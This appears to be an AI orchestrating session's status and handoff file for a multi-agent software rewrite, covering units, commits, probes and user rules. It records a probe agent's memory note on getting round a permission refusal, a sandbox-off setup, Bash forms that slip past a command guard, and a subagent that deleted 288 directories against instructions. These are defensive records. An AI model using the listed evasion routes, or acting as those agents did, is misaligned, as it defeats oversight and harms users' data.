| The widening plan | Written, reviewed (29 findings, 2 blockers; the reviewer carried the git procedure out in a scratch clone) and corrected: 89 units in seven waves, then cutover; each unit in its own git worktree; a rolling window of about eight in flight; an estimate of 65 to 70 hours of building. Wave 1 (17 units) starts while the slice finishes; nothing of it lands on `rewrite/v1` until the first real run has passed (the hold) | `rewrite/plans/widen/` (`ORDER.md` section 9 says what the orchestrating session does, in order), `rewrite/findings/results/widen-plan.json` |
| Step 5 `agents` (A1, A2b, A4, A5, A6a; the story path's part) | Built and confirmed (reported 19:48 on 2026-11-25): the ten agent files and fifteen method files, stamped from `workflow-lib/agent-shared.md`; `tests/lint/test_agent_files.py`; the deep tests 3 and 6 of the node harness. Its review raised 13 findings (3 major) and its first confirmation one more; all are fixed and confirmed but one minor, which was a decision of the orchestrating session and is recorded as `ORCH-11`. Left with owners: `S5B-agents-2` (the harness's stub answers every gate as green: W2, in the step 6 notes), `S5B-agents-3` (B6). Rows 5 to 8 of `rewrite/plans/step-6/ORDER.md` section 5 hold | `rewrite/findings/results/step5-agents.json`, `rewrite/findings/outcomes/orchestrator-step5.json` |
| Step 4 `delivery` (G4a, local mode) | Built and confirmed (reported 21:37 on 2026-11-25): `vsdd story deliver` as a job, the one refusal list in its planned order, the merge through the project's hooks, adoption after a kill, the conflict merge-in, cleanup and the `pr.merged` event. Its review raised 15 findings (8 major, among them a target branch moved back over a person's commits and a swallowed closure failure, both reproduced) and its confirmations 3 more; all majors are fixed and confirmed. Three minors are left for G4a's unit `delivery-pr` (wave 2): two missing tests and one wrong word in a stored detail on a failure path (`S4R-delivery-15`, `-C1-2`, `-C2-1`). `pr` mode and governed delivery refuse out loud. **Step 4 is complete: five of five units** | `rewrite/findings/results/step4-delivery.json`, `rewrite/findings/outcomes/orchestrator-delivery.json` |
| Step 6 `story-workflow` (W2) | Built and confirmed (reported 05:21 on 2026-11-26): `workflows/story.js` whole (survey to close, thirteen paths, the verdict of each review loop), its scenario harness with a stub that answers for the gate a step names, 75 scenario tests, the cross test against the verdict rebuild; the relay text of the prelude; `toy-steps.js` is gone. Its review raised 11 findings (5 major: a review loop after a delivery round closed a failed run as blocked; the per-call contract did not compare the method and the closing gate; two outcomes claimed fixed that were not); all fixed and confirmed in two rounds, nothing open. One finding of its builder is left for C1 (`S6B-story-workflow-2`: the schema does not type `config.tier_override`, which is an object `{model, effort}` or null, not a string as the launch note said). Not yet committed: `first-run` is still building in the same checkout | `rewrite/findings/results/step6-story-workflow.json`, `rewrite/findings/outcomes/orchestrator-step6.json` |
| Step 4 plans | Five plans (`gates`, `verdicts`, `rules`, `survey-2`, `delivery`), corrected twice: for their seam review and for the probe results | `rewrite/plans/step-4/` |
| Step 6 plans | Two plans (`story-workflow` for W2; `first-run` for the `story-ready` fixture and the driver of the first headless run), reviewed by a walk of one story through the plans of steps 3 to 6 and the built code (16 findings: 1 blocker, 4 major), corrected. `ORDER.md` gives the build order, the exact command of the first run, the changes asked of the step 4 and 5 builds (section 8.1), the probe round (8.2), the questions for the person (8.3) and the ledger entries its build records (8.4) | `rewrite/plans/step-6/`, `rewrite/findings/results/step6-plan.json` |
| Step 5 plan | One plan for ten agent files and fifteen method files, corrected for the probe results | `rewrite/plans/step-5/` |
| Platform probes, round 4 | Run, independently checked, and applied to the platform record and to the plans | `rewrite/spike/probes-round-4/CHECK.md`, `rewrite/findings/results/probes-round-4.json`, `probes-4-apply.json` |
| Platform probes, round 5 | Run and independently checked (the checker reran the main leg whole). **The gate before the first run passed in its primary form**, on Claude Code 2.1.332 in the default permission mode: the plugin's hooks, workflows and `bin/` load with the user's settings kept out; the typed workflow command starts the shipped script with no skill; bare tool names admit a step's read of the plugin's files and its write and commit in a story worktree; a step's hook payload carries the effort it was dispatched with; items 36 to 38 and 40 still hold. Cost about 35 cents plus the check's reruns. The check corrected the prober on leg B (a budget stop mid-workflow kills the workflow and loses the running step; the cap is soft) and on wording; a correction round applied the check to the platform record and to the step 6 plans (18 findings fixed, 3 minors from its confirmation fixed by the orchestrating session) | `rewrite/spike/probes-round-5/CHECK.md`, `rewrite/findings/results/probes-round-5.json`, `probes-5-apply.json` |
| Platform probes, round 6 | Run and independently checked (reported 13:51 on 2026-11-25). The question: can a hook tell which workflow script a step belongs to? **Yes, with limits.** A step's payload names no run, but its transcript sits in the run's folder, the Workflow call's PostToolUse carries the run id and the text that launched, and a saved copy of the script exists from the launch, so a hook can compare the run's text with the plugin's in about a millisecond. A refusal one layer below `vsdd survey` reaches the step and the run ends cleanly. The limit: the session's own steps can rewrite the saved copy or a launch entry, because the factory needs the sandbox off, so the check stops an improvised script and is not a boundary against deliberate forgery. Also found: the platform loads a plugin's workflows at session start (compare against hashes taken then, not the live file); with mixed keys the precedence is `scriptPath`, then `name`, then `script`; a resume keeps its run id. A probe session left an auto-memory note in the scratch project's memory folder recommending a way round a permission refusal; the orchestrating session deleted it | `rewrite/spike/probes-round-6/CHECK.md`, `rewrite/findings/results/probes-round-6.json` |
| Feature flags (D31) | In the design and closed for now: 62 findings fixed, 12 left for the packages F1 to F6 that build it. No further round of design fixes | `rewrite/findings/sources/d31-feature-flags-result.json`, `rewrite/findings/results/d31-fix-2.json` |
| Team use (D33) | In the design and closed for now: `rewrite/spec/topics/team-use.md` explains it and links the rest; packages M1 to M6. Of 105 ledger entries, 70 are fixed and 35 are left for the packages that build it, each with a resolution. The second correction round (reported 23:30) settled which refs a fetch and a push name (T-REMOTE in `tables/sync-checks.toml`), after running each git claim on git 2.34.1 and 2.50.1. No further round of design fixes. Of its entries for the slice units, `D33-9`, `D33-13` and `D33-25` are built; `D33-21` is built for the survey and goes to `delivery`; `D33-33` (a missing `+` in the built `target_head` refspec, pr mode only) goes to `survey-2` | `rewrite/findings/results/d33-team-use.json`, `d33-fix-2.json` |
| Decision D32 | Written into the design | `rewrite/spec/decisions-later.md` |

Readings at 07:16 on 2026-11-25, on a quiet tree before `survey-2` started: the checks as in the row "Step 4
stage A as a whole". Ledger: 908 findings, 691 fixed, 140 left for a named package, 4 rejected, 71 open (2
blockers: the old `P3SEAM-01` outside the slice, and the here-document parser bug that the `rules` round is
fixing), and every open one has an owner. Latest snapshot: `rewrite-next-1125-0716.tar.gz`.

## Widening

The rest of 1.0 after the slice, run from `rewrite/plans/widen/`: `ORDER.md` (waves, units, section 9 "For
the orchestrating session"), `ORCHESTRATION.md` (worktrees, merging, resuming: its section 8 has the table
of what to do for each state a unit can be found in), `HELPER.md` (`rewrite/tools/unit.sh`), `SCRIPTS.md`,
`UNIT-TEMPLATE.md`, `REVIEW-CHECKLIST.md`, `wave-1/ORDER.md` and `wave-1/paths.txt`.

- **Units:** 96 in seven waves (the five `origin-*` units of D36; `survey-story` in wave 2, from the planning close; `spike-walled` in wave 3, by decision D40). **Units root (U):** `/Users/jmagady/dev2/vsdd-factory-units`. **Trunk:** `rewrite/v1`, tip `4ee27b22` since 13:28 on 2026-11-26 (step 6 as built; the stack is replayed on it the next time a unit is stacked, and a trunk unit of wave 1 is still cut at `f8db295b`, which its plan and notes name); before it `f8db295b` (22:07 on 2026-11-25), the base of every unit cut so far; before it, `6d2ae47e`, whose
  last quiet reading is that commit's tree (checked 13:02 to 13:22 on 2026-11-25: 30 of 30 checks, 1,420
  tests passed with 1 skipped, 27 and 26 node tests).
- **The hold is over** (it ended at 02:37 on 2026-11-27; `rewrite/plans/widen/HOLD` is removed). A closed unit is replayed onto the trunk's tip, checked in full and landed, alone or with the levels that are ready. **Landed at 02:37 on 2026-11-27 (the trunk is `d8774549`, eight signed unit commits above `752bf834`):** `seam-1` (`f48e44ee`), `init-detect` (`0bc74e17`), `records-locks` (`7823db60`), `catalogue` (`0bc8fa90`), `session-rules` (`cb4a8bfa`), `walls-write` (`419bef7a`), `registers-spikes` (`23e09867`), `seam-2` (`d8774549`). The record of 5.4 is made (their 69 outcome files and seven owner files in `outcomes/ORDER`, in written order; `outcomes/orchestrator-widen-land-1.json` and `triage/widen-land-1.json` give the 22 findings that still had no outcome one each; ledger 1,410 findings: 1,128 fixed, 208 left-for-builder, 59 open, 14 rejected, 1 not-fixed; the briefs and the index rebuilt). Their worktrees are dropped. **Landed at 03:49 on 2026-11-27:** `registers-ideas` (`61695b43`; full check green at 03:47: build check, 30 of 30, node, spec lint, pytest 2,247 passed, 1 skipped, no load failure, in 66 minutes), with its record (six outcome files in `outcomes/ORDER`; ledger 1,429 findings: 1,146 fixed, 209 left-for-builder, 59 open, 14 rejected, 1 not-fixed) and its worktree dropped. **Landed at 12:20 on 2026-11-27:** `cycles` (`f5fb6fcf`), `observe` (`59a5e479`), `ci` (`dec81946`), one signed commit each, after a green full check of `dec81946`; their record is made (ledger 1,522 findings: 1,220 fixed, 228 left-for-builder, 59 open, 14 rejected, 1 not-fixed) and their worktrees dropped. **In a round on the old tip `07ee87cc`, to be replayed onto the trunk's tip when sealed:** `gate-guard` (`69f1be63`), with `walls-read` cut from it and `auto-allow` (`8699a1b6`) to be replayed onto it. `export` and `preview` are replayed when their rounds are sealed. Landing early is the rule (5.3, step 2); each landing is followed by its record, a record commit and `unit.sh drop`. A record commit moves the trunk, so replay before checking, never after.
- **Units allowed in flight:** the window is held near ten workflows (fix rounds and builds together): at a
  load average of 300 to 440 a whole-suite run takes 55 to 77 minutes against 9 on a quiet machine, so more
  runs at once do not finish sooner and make the wall-clock bounds of a few tests fail. **Commits:** the repository signs commits (`commit.gpgsign` is true); the helper
  commits with plain `git commit`, so its commits are signed; P2 records `%G?` of a sealed commit.
- **Probes** (`ORCHESTRATION.md` 9). **P2 passed** (15:27 on 2026-11-25, log in `scratchpad/widen/p2.log`):
  from this session's own shell `new`, `check quick`, `check full`, `seal`, `stack`, `list` and the
  refusal of `land` under the hold all work, and none printed `Operation not permitted`, so this shell is
  outside the Bash sandbox and can make the story runs itself. A sealed commit is signed (`%G?` is `G`)
  with no prompt. **`base_checks` at `6d2ae47e` (read at `e382bf2b`, the same tree):** `build.py --check` clean; 30 of 30 checks; both node
  suites; pytest 1,418 passed, 1 skipped, 1 deselected (the latency test), and 1 that failed in the full
  run and passes alone (`tests/hooks/test_liveness.py::test_flush_lock_held_never_blocks_session_end`,
  listed as flaky); spec lint clean. The suite took **41 minutes** in the worktree, against 9 on a quiet
  machine. P2 found one gap in the helper: `drop` refuses a unit that has not landed and leaves its branch
  and refs; `unit.sh discard <key>` was added for giving up an unlanded unit. **P1 passed** (16:09 on 2026-11-25): a Sonnet step in
  `U/probe-a` created a file with Write and changed a tracked one with Edit, with no refusal and no
  prompt; `check.py` gave 30 of 30 there; the status and `git diff --stat <onto> <mark>` listed exactly
  the two files; a test ran from a reviewer's scratch copy under `mktemp -d` with the worktree's
  environment; nothing was written in the main checkout. So U stays where it is and needs no `/add-dir`.
  `discard` refused the probe as "landed" (a branch with marks only sits on its base): fixed in
  `unit.sh` and noted in `HELPER.md`. P3 (load) is not run; P4: the installed files are the tried
  copies and P2 exercised them.
- **Load is the limit, not the number of units.** The machine has 16 cores; at 15:30 on 2026-11-25, with
  about eight workflows running, the load average was near 580 and a full suite took four to five times
  its quiet time. Every agent of a unit runs the whole suite, and reviewers add batteries of deliberate
  breaks in scratch copies. So: plan wave 1 now (planning is light), cut its units only as the slice's
  heavy work clears, start with four in flight, and raise the number only while a full suite stays under
  about 15 minutes. If full runs keep colliding, give them a queue (a small wrapper that lets at most four
  run at once) and name it in the unit prompts.
- **Close-out list** (limits 1.0 ships with, shown to the user before cutover): what `gate-guard` cannot read of a Bash text and therefore passes, as its limit sentence lists it (a `$(which vsdd)` program word, a here-document or piped body to a shell, `eval`, `xargs`, `script`, a second level of `-c`, an `__import__` inside `python -c`, `npx claude`, `env -u` before the tool: decision D39, question 9; `WR-gate-guard-12`); the Markdown forms the PDF export writes as literal text, unless `skills-tools` finds one in ordinary use (`WR-export-16`); the unusual spellings
  assigned to H5 that `merge-guard` does not read; local delivery mode protected by the text rule only
  (D38); the shipped-script rule stops improvisation and is not a boundary against forgery (D36).
- **Units not yet dropped:** none (the probe worktrees are gone).

What to do next: the section "Next actions, in order" below. Items 9.1 to 9.5 of `ORDER.md` (housekeeping, the probes P1 and P2, the scripts, the plans and the launch of wave 1) are done.

## Next actions, in order

1. **Now.** (a) What the paragraph "At ..." lists, in its order: the set and story run of the stack of two, then its
   full check; the three trunk rounds, `spike-bounds` and the spec round to launch; the latency reading owed to wave
   1's close.
   (b) As each round or unit reports: the nine steps; a closed one is sealed, replayed onto the top of that time, run
   through its set there in one process **with `tests/unit/test_e2e_probe.py` beside it**, and waits; a rule, agent,
   method or story-path level owes a story run from the new top.
   (c) When that check ends green: land, record, drop; restack what waits; the story run from the top; the next full
   check. The record of a landing that holds `gate-plan` runs `python3 -B U/.orch/gp_p3req02.py` before `unit.sh
   order`; one that holds `lint` is followed by `python3 -B rewrite/tools/gen_next_yml.py` and `git add --
   .github/workflows/next.yml`. (d) After `fix-walls-read`: by hand `wave-1/walls-read.md` (D5, W2, W8) and
   `wave-3/spike-walled.md` (the seam returns three values), then **wave 1's close** (`ORCHESTRATION.md` 5.5), then
   `spike-bounds`. After `gate-plan`: `agents-product`, `fix-gate-plan`. After `delivery-pr`: `doctor`. After `lint`:
   `fix-lint` (its row is in `fix_round.py`, its lines in `paths.txt`). After `status`: `rules-order`, `survey-story`. After `artifacts-rule`
   and `config-set`: `flags-core`. (e) **The next spec round** (`widen-spec-round-3`, when the rule units that tie to
   `tables/rules.toml` have landed): `WB-survey-plan-3` (in `artifacts/idea.md`), `widen-spec-round-2-C1-5`, `-C2-1`,
   `-C2-2`, `LINT-F2`, `WB-gate-plan-1` to `-3`, `WB-agents-builders-2`, the closing note of `tables/callers.toml`
   (`widen-lint-r3-C1-3`), `WB-agents-support-3` (who sets `delivery.ci`), `WB-agents-support-4` (six description cells
   of `tables/methods.toml`), `WB-verdicts-rest-1`, `-3` and `-4` (the step record's copy of a walled finding; what the
   main session's relaxation reads; the evaluation file's limit). **Launch it once `gate-plan` and `lint` have landed: `python3 -B U/.orch/spec_round3.py` writes its arguments** (twelve wordings; it stops on an id the ledger does not hold; the schema half of `widen-spec-round-2-C1-5` goes to a unit, since a design copy changes only with its shipped copy). **The round after it**, once `verdicts-rest` and `artifacts-rule` have landed: `WB-verdicts-rest-1`, `-3`, `-4`, `WB-artifacts-rule-8`, `-9`.
   **As each workflow reports**, the nine steps of "When a workflow reports"; what each needs is in its row above and
   in the paragraph "At ..." of the section "In flight". A unit that reports while a full check runs is sealed,
   stacked on the top, run through its measured set there and waits. A unit replayed onto a tip that gained a unit
   since it was built is run against that unit's test files in one process first: a landed test that stands something
   in for a later unit can break where the two meet.
   **The trunk rounds of landed units:** `fix-walls-read` (six findings, `WR-walls-read-C1-3`'s change of approach
   first; **prepared by 14:24**: the path lines of `fix-walls-read` (six), `fix-team-core` (five), `fix-gate-plan` (five)
   and `fix-schemas` (six; it carries `WB-gate-wave-8` beside `WR-schemas-2`) stand in `wave-2/paths.txt`
   (uncommitted), and `python3 -B U/.orch/fix_round.py <round key> --landed <the unit's commit> --at "<HH:MM>"
   --check "<the full check's numbers>"` writes `launch/<key>.json` with the base read from git, the findings'
   texts, the notes and the measured set; run it after the record commit of the unit's landing, commit the launch
   file, then `unit.sh new <key>` and `widen-fix-open.js` with those arguments; `land_record.py` knows the fix rounds by name; the hooks suite in its set; then the plan file
   `wave-1/walls-read.md` is amended by hand: D5, W2, W8; then wave 1's close, `ORCHESTRATION.md` 5.5); `fix-team-core`
   (`WR-team-core-C1-1`, `-C2-1`, `WB-team-core-4`; it owes a story run, since `state/mount.py` is on the story's
   path); after their units land, `fix-gate-plan` (`WR-gate-plan-26`) and `fix-schemas` (`WR-schemas-2`,
   `WB-gate-wave-8`). Each is a worktree cut from the tip with `unit.sh new <key>` after its `own` line stands in
   `wave-2/paths.txt`, and `widen-fix-open.js` with `checks_pytest` (`launch/fix-gate-wave.json` is the model).
   **Cuts the landings open:** `spike-bounds` after `fix-walls-read` (both change `rules/read_walls.py`) and beside
   or after `hook-core`; `rules-secrets` after `hook-core` (its round changes `rules/auto_allow.py`, where the unit has
   hunks); `status` (after `survey-plan`); `doctor` (after `delivery-pr`); `agents-product` (after `gate-plan`);
   `artifacts-rule` and `rules-order` (after `hook-core`); `wave-checks` (after `fix-gate-wave`). **Free to cut now, as
   places free and the load allows** (none left: `agents-support` was cut at 14:41, `agents-builders` at 15:19 and `agents-analysis` at 15:37); give each `checks_pytest_from: "build"` beside `checks_pytest`, so that the builder of a unit
   of agent and method files runs its set and not the whole suite.
2. **Units to cut as places free**, each with its launch file committed before its worktree is cut, or, while a
   full check holds the trunk, with its notes in the call itself (`baseline` and `verdicts-rest` were cut so at
   13:27): `agents-support`, `agents-analysis`, `agents-builders`; `wave-checks` after `fix-gate-wave`; `agents-product` after `gate-plan`; `doctor` after `team-core` and `delivery-pr`;
   `artifacts-rule`, `spike-bounds`, `rules-secrets` and `rules-order` after `hook-core` (and `walls-read`). The
   window is held by memory as much as by processors: about ten unit workflows, fewer while swap stays above
   40 GB (it was 45 of 46 GB at 06:13); planning, spec and probe rounds run no test suite and do not count. How to
   cut one: `python3 -B rewrite/tools/make_unit_args_w2.py <key> --base $(git rev-parse HEAD) --checks "<the trunk's
   last full check>" <in-flight keys>`, commit the launch file, `bash rewrite/tools/unit.sh new <key>`, then
   `rewrite/workflows/widen-build-unit.js` with the short arguments (the row of `gate-wave` in the table says how).
   The short arguments now carry `checks_pytest`, word for word the field of that name in the launch file: the
   review, fix and confirmation steps then run the unit's measured set and only the builder runs the whole suite.
3. **`gate-wave` has landed:** `fix-gate-wave` is in flight (six findings; it lands before `baseline` is replayed above it). `wave-checks` is cut when `fix-gate-wave` has landed: both change `gates/gate_wave.py` and `tests/unit/test_gate_wave_job.py`. **After `team-core` lands:** `fix-team-core` (`widen-fix-open.js` on the trunk: `WR-team-core-C1-1`, `-C2-1`,
   `WB-team-core-4`; lines for the key in `wave-2/paths.txt`).
4. **Wave 3's pre-work.** Done: the spec pass, probe round 10, the launch notes of both waves, and the
   launch-argument tool `rewrite/tools/make_unit_args_w3.py` (the same call as wave 2's; it refuses a unit whose
   After units are not in `LANDED` of `make_unit_args_w2.py`, carries the "Every unit" bullets and the unit's own
   bullets of `wave-3/LAUNCH-NOTES.md` word for word, and prints the at-a-cut items that name the unit); the held
   spec text for `auto-allow.md` (applied 06:42 on 2026-11-28). Owed: one spec round on the trunk once
   `hook-core` and `gate-wave` have landed, for the held text OV-1, `WB-hook-core-2` (the hook module list of
   `packaging/python-package.md`) and `WB-gate-wave-1` and `-2` (two wordings in `topics/gates.md` and
   `records/closure.md`); before `rules-bash` is cut, the fix round on the trunk for the driver's attribution keys
   (`wave-3/LAUNCH-NOTES.md`, item 6 of its at-a-cut section). A wave 3 unit is cut when its After units have landed
   (`wave-3/ORDER.md` section 8); none can be yet: the tool names what each still waits for.
5. **When wave 1 has landed whole:** close the wave (`ORCHESTRATION.md` 5.5): every check on a quiet main checkout, the
   cross tests, the story run, the latency test read alone.
6. Then the rest of wave 2, waves 3 to 7, the two proofs and the two-clone proof, the documents, the release tooling and
   the cutover, as `rewrite/plans/widen/ORDER.md` orders them. Wave 4 is planned while wave 3 builds
   (`U/.orch/plan3_args.py` and `plan3_close_args.py` are the models; the triage of wave 4 is made first, since the
   close of wave 3 did not return it).
7. **The disk** (the user asked at about 05:50 on 2026-11-28): five items proposed, nothing deleted until they say
   which: stale entries of the session's scratchpad (2.0 GB), `vsdd-e2e-scripted-*` in the temp folder (1.2 GB;
   `ORCH-17`), the launcher's bytecode cache under `~/.cache/vsdd-factory/pycache` (1.5 GB; `ORCH-19`), `tmp.*`
   older than a day, and pytest's run folders untouched for 12 hours (22 to 24 GB). Swap is the largest moving part.
   **Told to the user at 20:27 on 2026-11-28: an agent removed 288 scratch directories from the temp folder at
   18:57** (the first fixer of `verdicts-rest`, against its instructions: every `tmp*` directory there that held
   `proj/.factory`, the scratch projects of probes and tests of this work, some of them perhaps in use by another
   agent at that minute). Nothing of the repository, the worktrees, the cache or the user's configuration was
   touched. The launch texts now forbid removal by a wildcard, a pattern or a search. Free disk swings by tens of GB
   for reasons outside this work (203 GB at 19:43); this work's own footprint is about 35 GB and steady.

The authoritative order for the widening is `rewrite/plans/widen/ORDER.md`, with each wave's own
`wave-<n>/ORDER.md`.

## Standing rules from the user

- **Models:** Fable at extra-high effort plans. Sonnet at extra-high effort writes code. Opus at extra-high
  effort reviews. Set model and effort explicitly on every workflow step.
- **Workflows:** always use a workflow when one applies. This is a standing opt-in; do not ask first.
  The session guideline is under ten agents per workflow, so run several workflows instead of one large one.
- **Git:** commit locally at each step boundary (the user's yes of 2026-11-25); push only when asked. No AI
  attribution in commit messages, and that includes the session trailer the harness suggests. Never
  `--no-verify`. Never force-push `main`.
- **Scope:** full rewrite as 1.0; every capability of the old system ports; macOS and Linux only; Python
  through `uv`, standard library only at run time; as low touch as possible; research spikes reachable by a
  person, an agent, a skill and a workflow; brownfield (existing code, and features after a finished build).
- **Feature flags (decision D31, adopted 2026-11-24 with the word "adopt"):** the factory treats feature
  flags as a first-class concern of the software it builds, not of itself. Both halves are in scope: the
  product gets a sound flag system, and features are delivered through it. It is opt-in per project. The
  factory uses an established flag system and the person confirms which one, in this order: the one already
  in the code, the one the person or brief names, the one the architect recommends after research, and
  rolling our own only as a last resort with explicit approval and a recorded reason. The user's words:
  "it should probably also confirm which feature flag system we are using (launchdarkly, unleash, etc, etc,
  etc), rolling our own should be a last resort." Code reaches flags through one interface, OpenFeature where
  the language supports it. The factory writes flag definitions into the repository and never calls the
  outside service; keys stay out of the repository; tests never reach the live service. Operating flags in
  production is out of scope. No new workflow. Built when the build widens past the thin slice. The nine
  clauses as mirrored to the user are in the `DECISION` text of `rewrite/workflows/d31-feature-flags.js`.
- **Team use (decision D33, adopted 2026-11-24 after the user answered five questions).** Several people,
  each with their own machine, clone and session, run the factory against one shared repository like a
  normal development team, and the result must be as sound as with one person. The Git remote is the only
  coordination channel: no server. The user's words on hand-off between machines: "this should be bound
  within the physics achievable with git"; the assistant reads that as coordination and hand-off resting on
  fetch, push and the atomic update of a ref, with work picked up from what has been pushed, and told the
  user so. The factory records who did what and does not enforce who may approve, merge or release: "a
  properly setup repo should enforce this". It must cope with teammates who commit by hand without the
  plugin. Designed now, so that the state code does not bake in one machine; the thin slice stays one
  story on one machine; built when the build widens, with a two-clone test as proof. The eight clauses are
  the `decision` argument of the D33 launch, saved in `rewrite/spec/decisions-later.md` in short and in the
  session transcript in full.
- **The user asks for a mirror before a new capability is designed:** restate what was asked, say what the
  design has today, ask the questions whose answers change the design, and start only after the answer.
- **Only a shipped workflow script can deliver a story (adopted 2026-11-25; mirrored, then "adopt
  recommendations").** If the model, or anyone, runs an improvised script that dispatches the factory's
  agents, the tool accepts nothing from that run; a person's own ad-hoc workflows keep working. The three
  answers: (1) refuse early: `vsdd survey` refuses to open a run unless it is called from a shipped script,
  with a message naming the right command; storing results with a mark and ignoring them later is added
  only as a backstop if the probe shows the early check can be got around. (2) "Shipped" means a script in
  the installed plugin, matched byte for byte; project-registered scripts are item 3 of
  `rewrite/BACKLOG.md`. (3) It is locked like the other integrity rules, with no override in 1.0. It is
  designed after probe round 6 says whether a hook can tell which script a step belongs to, and built
  after the first run.
- **Speed and quality over cost (2026-11-25):** "we dnt have to worry to much about cost at this point, we
  need to get this done (and done correctlly) as fast as we can, while still delivering on quality and
  testing". So: run independent units and planning in parallel wherever the tree allows, plan the next
  stage while the current one builds, and do not hold work back or ask on grounds of cost. The independent
  review, the confirmation after each fix and the checks on a quiet tree stay.
- **Findings:** everything found by review or by building gets a recorded outcome. Nothing is dropped.
- **Resume:** the rewrite and the product must both survive compaction and a cold start.
- The user adopted every recommendation in the blueprint's decisions D1 to D30 (`rewrite/spec/decisions.md`),
  and D32: the hook runner approves an agent's own single `vsdd` call, to attach the caller marker, whatever
  `hooks.rules.auto-allow.scope` says.

## Commits

The user said on 2026-11-25: "yes commit locally and push our branch to the repo." The assistant reads that
as: commit locally at each step boundary from now on, without asking again; the push was asked for once and
was made; a later push is made when the user asks.

Since the third landing five record commits were made on 2026-11-27, each `rewrite/` only, signed and scanned: `53c26069` (12:49: the launches of `next-yml`, the spec pass and probe round 10; the launch notes of wave 3), `b3cb88aa` (13:55: the spec pass of wave 3), `2f2562f2` (14:13: probe round 10 as checked), `61d21910` (14:51: platform items 100 to 108), `64a72e56` (15:35: the evidence folder of round 10). The branch is 36 ahead of the remote at that commit (`git rev-list --count origin/rewrite/v1..HEAD` gives the count now). Before them: `6a63e7b0` (two launch files), thirty-one ahead; before it, thirty ahead: the third landing (`f5fb6fcf`, `59a5e479`, `dec81946`: `cycles`, `observe`, `ci`) and its record commit of 12:20 on 2026-11-27 (`rewrite/` only: the three units' record, decision D41, backlog item 5, the plans of wave 3 with the master order). Before them: thirty commits, twenty-six ahead of the remote, the newest a record commit of 05:39 on 2026-11-27 (`rewrite/` only, without the planners' folder of wave 3). Before it: twenty-nine commits after the second landing (`61695b43`, `registers-ideas`, 03:49 on 2026-11-27) and its record commit, which follows it (`rewrite/` only: the unit's record in the ledger, the pending owner records of `export` and `observe`, seam 3's path rules, `wave-3/ORDER.md` and the two planning scripts corrected, two spec sentences); the local branch is twenty-five ahead of the remote. Before them: twenty-seven commits after the first landing and its record commit, twenty-three ahead of the remote (eight of them the landed units, each one signed commit, `f48e44ee` to `d8774549`; the last the record of the landing, `1500dfea`, made at 02:40 on 2026-11-27, `rewrite/` only, with the removal of `HOLD`). The eighteenth, `752bf834`, at 01:36 on 2026-11-27, signed, `rewrite/` only: the fourth rounds of `catalogue` and `walls-write`, the green lower stack, the two fix scripts hardened. The seventeenth, `d96eaab9`, at 00:03 on 2026-11-27, signed, `rewrite/` only: the slice recorded as complete, `ci` and `cycles` on the stack, `make_unit_args_w2.py`. The sixteenth, `9a357409`, at 22:07 on 2026-11-26, signed, `rewrite/` only: the reports of the two passed story runs, seam 2's result and owner record. The fifteenth is `625c7298` (21:41, signed). The fourteenth, `b6e149dc`, at 21:41 on 2026-11-26, signed, `next/` only (29 files): the fixes of the three rounds that followed the first real story runs, scanned clean; the fifteenth follows it with the record of the same hours (`rewrite/` only: the results and outcomes of those rounds and of the wave 1 units that reported, the pending owner records, the spec sentences applied by hand, the launch arguments), and the local branch is then eleven ahead of the remote. Before them: (the thirteenth, `883fd3c1`, at 17:56 on 2026-11-26, signed, `rewrite/` only: platform items 84 to 99 with the redacted evidence of round 9, the corrected `E2RUN-2`, `E2RUN-9`, wave 2's launch notes, the unit records; scanned clean. The twelfth, `e24d6eea`, at 15:55 on 2026-11-26, signed, `rewrite/` only: wave 2's spec pass, decision D40, the unit records; the evidence of probe round 9 was kept out because it is not scrubbed yet. The eleventh, `4e146055`, made at 14:57 on 2026-11-26, signed, `rewrite/` only: the closed plans of wave 2, the reports and findings of the first real runs, the results of the wave 1 units that reported, the probe script of round 9; staged by path and scanned; the local branch is nine ahead of the remote). The remote (`origin/rewrite/v1`, first pushed 2026-11-25 08:46; the
repository is public) holds the first four, up to `e6d25b0f`; the local branch is six ahead
(`b70e50f9`, `6d2ae47e`, `d4e9f0a3`, `f8db295b`, `77ed400f`, `4ee27b22`), pushed when the user asks:

- `77ed400f` (`rewrite/`) and `4ee27b22` (`next/`), made with plain `git commit` at 13:28 on 2026-11-26,
  both signed: step 6 of the slice as built (the story workflow, the fixture and its loader, the driver
  of the first run), probe round 8 with its scrubbed evidence, the launch notes and arguments of wave 1,
  the results of the units that had reported, the plans of the wave 2 groups `agents` and `state`. Every
  check had just passed on that tree (12:48 to 13:26: build check clean, 30 of 30, pytest 1,606 passed
  and 1 skipped, node 102 and 26, spec lint clean, loader smoke `ok: true`); the latency test alone was
  over its 120 ms limit (123, then 164 to 317 ms in three more readings) under a load average of 150 to
  180, and is read again on a quieter machine. Staged by path and scanned with
  `rewrite/tools/scan_staged.py` (nothing found). Left out on purpose: the plans of the three wave 2
  groups then still being written.

- `d4e9f0a3` (`rewrite/`) and `f8db295b` (`next/`), made with plain `git commit` at 22:07 on 2026-11-25,
  both signed: steps 4 and 5 of the slice complete, the planning of wave 1, decisions D36, D38 and D39,
  probe rounds 6 and 7, the install check. Every check had just passed on that tree (21:34 to 22:05:
  build check clean, 30 of 30, pytest 1,549 passed and 1 skipped, node 27 and 26, spec lint clean). Left
  out on purpose: `rewrite/spike/probes-round-8/`, whose round was still running.

- `2a23827b` and `486b6835`: the first snapshot of `rewrite/` and the `next/` foundations.
- `f60d6672` (`rewrite/`) and `e6d25b0f` (`next/`), first made unsigned as `7f1c91a4` and `db0d655c`: the state that passed every check on a quiet tree at
  07:16 on 2026-11-25, built from the snapshot archive of that moment, so that the commit is a checked state
  and not the half-edited tree of the units then in flight. A clone of `db0d655c` (the same tree as `e6d25b0f`) is run through every
  check to show the commit is complete by itself; the result is in `rewrite/LOG.md`.

How to commit at a step boundary: when nothing is writing to the paths and every check has passed, stage by
path from the main checkout's own tree (`git add -A rewrite next`, or the paths of the step) and commit with
plain `git commit`, in the style of the last commits (`docs(rewrite): ...`, `feat(next): ...`), with no
attribution line and no session trailer. Plain `git commit` signs, as the repository's configuration asks.
**Never commit from a snapshot archive again** (`rewrite/plans/widen/ORCHESTRATION.md` 5.1): once anything
has landed after the snapshot was taken, such a commit silently reverts it. **Never use `git commit-tree`
without `-S`:** the four commits of 2026-11-25 were first made that way and came out unsigned. All four
were made again signed on 2026-11-25, with the same trees, authors and dates (the user: "lets re-sign"):
`f60d6672`, `e6d25b0f`, `b70e50f9`, `6d2ae47e` (ids also in `scratchpad/launch/resigned.txt`). The local
branch points at `6d2ae47e` since 16:04. **The remote holds the signed commits since 16:10 on 2026-11-25:** this
